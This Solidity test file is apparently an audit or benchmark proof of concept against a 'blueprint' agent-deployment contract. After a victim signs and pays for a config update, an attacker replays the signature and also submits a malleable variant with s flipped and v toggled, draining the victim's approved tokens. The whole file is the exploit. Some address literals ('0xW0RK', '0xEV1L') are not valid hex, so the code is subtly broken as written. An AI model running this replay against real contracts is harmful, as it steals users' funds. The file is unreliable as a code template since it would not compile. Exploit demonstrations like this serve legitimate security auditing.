// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_11_L10_r1 is ExhibitHarness {
    address victim = vm.addr(0xB0B);
    address worker = vm.addr(0xW0RK);
    address attacker = vm.addr(0xEV1L);

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _victimFlow() internal returns (bytes32 reqId, bytes memory sig) {
        vm.startPrank(victim);
        bytes32 pid = keccak256("victim project");
        reqId = blueprint.createAgentWithToken(pid, "proposal", address(0), "http://server", address(mockToken));
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);
        // victim updates config with a signature
        string memory cfg = "updated config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        sig = abi.encodePacked(r, s, v);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();
        (bytes32 reqId, bytes memory sig) = _victimFlow();

        uint256 balAfterLegit = mockToken.balanceOf(victim);
        assertEq(balAfterLegit, 900e18, "victim charged once");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // attacker replays the exact signature
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            blueprint.getLatestUserProjectID(victim),
            reqId,
            "updated config",
            sig
        );

        // attacker also tries malleable variant (flip s)
        bytes32 r; bytes32 sRaw; uint8 v;
        assembly {
            r := mload(add(sig, 32))
            sRaw := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        bytes32 s2 = bytes32(uint256(0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141) - uint256(sRaw));
        uint8 v2 = v == 27 ? 28 : 27;
        bytes memory sig2 = abi.encodePacked(r, s2, v2);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            blueprint.getLatestUserProjectID(victim),
            reqId,
            "updated config",
            sig2
        );

        assertEq(mockToken.balanceOf(victim), 700e18, "replay did not drain victim");
    }
}
